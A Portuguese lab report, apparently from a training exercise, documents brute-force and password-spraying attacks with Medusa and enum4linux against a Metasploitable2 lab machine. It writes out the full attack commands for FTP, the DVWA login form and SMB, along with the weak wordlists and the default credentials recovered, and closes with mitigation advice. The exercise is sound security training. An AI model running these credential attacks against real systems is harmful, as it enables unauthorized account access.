# Simulando_um_Ataque_de_Brute_Force_de_Senhas_com_Medusa_e_Kali_Linux
Atividade de simulação de ataque usando Kali Linux e a ferramenta Medusa.

=====================================================
RELATORIO DE ATIVIDADE - TESTES DE SENHA E AUTENTICACAO
=====================================================

1. OBJETIVO
-----------
Avaliar a robustez de mecanismos de autenticacao (FTP, formulario
web DVWA e SMB) por meio de ataques simulados de forca bruta e
password spraying em ambiente controlado de laboratorio.

2. AMBIENTE DE TESTES
----------------------
- Maquina atacante: Kali Linux
- Maquina alvo: Metasploitable2 (IP 192.168.56.101)
- Ferramentas utilizadas: Medusa, enum4linux
- Wordlists utilizadas: wordlists simples customizadas (usuarios e
  senhas), criadas via comando echo diretamente no terminal

=====================================================
3. ATAQUE 1 - FORCA BRUTA EM FTP
=====================================================

3.1 Ambiente
- Alvo: Metasploitable2 (IP 192.168.56.101)
- Servico: FTP (porta 21)

3.2 Wordlists simples
Usuarios (users.txt):
    user
    msfadmin
    admin
    root

Senhas (pass.txt):
    123456
    password
    qwerty
    msfadmin

Comandos de criacao:
    echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
    echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

3.3 Comando utilizado
    medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

3.4 Funcionamento
O Medusa testa todas as combinacoes entre as wordlists de usuarios
e senhas diretamente contra o servico FTP, reportando quais pares
de credenciais permitem autenticacao bem-sucedida.

3.5 Validacao de acesso
A validacao foi feita por meio do proprio retorno do Medusa, que
indicou a combinacao de usuario e senha valida para autenticacao
no servico FTP do Metasploitable2, confirmando o acesso real ao
sistema com a credencial exposta.

3.6 Resultado
Usuario: msfadmin
Senha: msfadmin
Evidencia: ver imagem em anexo (print do terminal com o resultado
do Medusa exibindo a credencial valida)

3.7 Recomendacoes de mitigacao especificas
- Desabilitar login FTP anonimo e contas padrao (ex: msfadmin)
- Politica de senha forte e expiracao periodica
- Bloqueio de IP apos multiplas tentativas falhas
- Substituir FTP por protocolo com criptografia (SFTP/FTPS)


=====================================================
4. ATAQUE 2 - AUTOMACAO DE TENTATIVAS EM FORMULARIO WEB (DVWA)
=====================================================

4.1 Ambiente
- Alvo: Metasploitable2 (IP 192.168.56.101)
- Ferramenta de reconhecimento: Medusa, utilizado para identificar
  os campos esperados pelo backend do formulario de login do DVWA
  (username, password, Login)

4.2 Wordlists simples
Usuarios (users.txt):
    user
    msfadmin
    admin
    root

Senhas (pass.txt):
    123456
    password
    qwerty
    msfadmin

Comandos de criacao:
    echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
    echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

4.3 Comando utilizado
    medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
    -m PAGE:'/dvwa/login.php' \
    -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
    -m 'FAIL=Login failed' -t 6

4.4 Funcionamento
O Medusa testa todas as combinacoes entre os usuarios e senhas das
wordlists contra o formulario de login do DVWA, identificando
tentativas bem-sucedidas a partir da ausencia da string definida
em FAIL=Login failed na resposta do servidor.

4.5 Validacao de acesso
A validacao foi feita a partir do retorno do Medusa, que apresentou
o usuario e a senha validos para autenticacao no formulario de
login do DVWA. A credencial foi utilizada para confirmar o acesso
ao sistema via navegador.

4.6 Resultado
Usuario: admin
Senha: password
Evidencia: ver imagem em anexo (print do terminal com o resultado
do Medusa / print do login realizado no DVWA)

4.7 Recomendacoes de mitigacao especificas
- Implementar bloqueio de conta apos N tentativas falhas
- Uso de CAPTCHA apos tentativas sucessivas
- Monitoramento de requisicoes repetidas ao mesmo endpoint de login


=====================================================
5. ATAQUE 3 - PASSWORD SPRAYING EM SMB COM ENUMERACAO DE USUARIOS
=====================================================

5.1 Enumeracao de usuarios
Comando utilizado:
    enum4linux -a 192.168.56.101 | tee enum4_output.txt

Objetivo: obter a lista de usuarios validos do sistema para que o
ataque de password spraying teste poucas senhas por usuario (ao
inves de muitas tentativas no mesmo usuario), reduzindo a chance de
acionar mecanismos de bloqueio de conta.

5.2 Wordlists simples
Usuarios (smb_users.txt):
    user
    msfadmin
    service

Senhas (senhas_spray.txt):
    password
    123456
    Welcome123
    msfadmin

Comandos de criacao:
    echo -e "user\nmsfadmin\nservice" > smb_users.txt
    echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

5.3 Comando de execucao (password spraying)
    medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt \
    -M smbnt -t 2 -T 50

5.4 Validacao de acesso
A validacao foi feita a partir do retorno do Medusa, que indicou
uma credencial valida entre os usuarios enumerados via enum4linux,
confirmando o acesso a um dos usuarios do sistema por meio da
tecnica de password spraying. O resultado corresponde ao usuario
padrao do Metasploitable2 (msfadmin).

5.5 Resultado
Usuario: msfadmin
Senha: msfadmin
Evidencia: ver imagem em anexo (print do terminal com o resultado
do Medusa exibindo a credencial valida)

5.6 Recomendacoes de mitigacao especificas
- Desabilitar enumeracao anonima de usuarios via SMB (RestrictAnonymous)
- Politica de bloqueio de conta por tentativas falhas
- Segmentacao de rede para limitar exposicao do servico SMB


=====================================================
6. ANALISE E CONCLUSAO
=====================================================

6.1 Comparacao entre os metodos
- FTP (forca bruta): ataque direto e rapido devido ao numero
  reduzido de combinacoes testadas; alta detectabilidade por
  concentrar multiplas tentativas no mesmo usuario.
- DVWA (automacao de formulario web): exigiu etapa extra de
  reconhecimento dos campos do formulario antes da automacao;
  mais lento que o FTP por depender de requisicoes HTTP completas.
- SMB (password spraying): abordagem mais furtiva, pois testa
  poucas senhas por usuario (ao inves de muitas tentativas no
  mesmo usuario), reduzindo a chance de acionar bloqueios de conta;
  dependeu de enumeracao previa de usuarios via enum4linux.

6.2 Principais vulnerabilidades identificadas
- Uso de credenciais padrao e senhas fracas/previsiveis
- Ausencia de bloqueio de conta apos tentativas falhas
- Enumeracao anonima de usuarios permitida via SMB
- Ausencia de mecanismos de protecao contra automacao no
  formulario de login (ex: CAPTCHA, rate limiting)

6.3 Recomendacoes gerais de mitigacao
- Politicas de senha forte (complexidade minima e expiracao)
- Bloqueio de conta apos N tentativas falhas de autenticacao
- Uso de autenticacao multifator (MFA)
- Monitoramento e alertas de tentativas de login (SIEM/IDS)
- Desabilitar servicos e contas padrao nao utilizadas
- Restringir enumeracao anonima de usuarios (SMB)


=====================================================
7. REFERENCIAS
=====================================================
- Medusa (parallel login brute-forcer) - documentacao oficial
- enum4linux - ferramenta de enumeracao SMB/Samba
- DVWA (Damn Vulnerable Web Application) - documentacao do projeto
- Metasploitable2 - documentacao do projeto
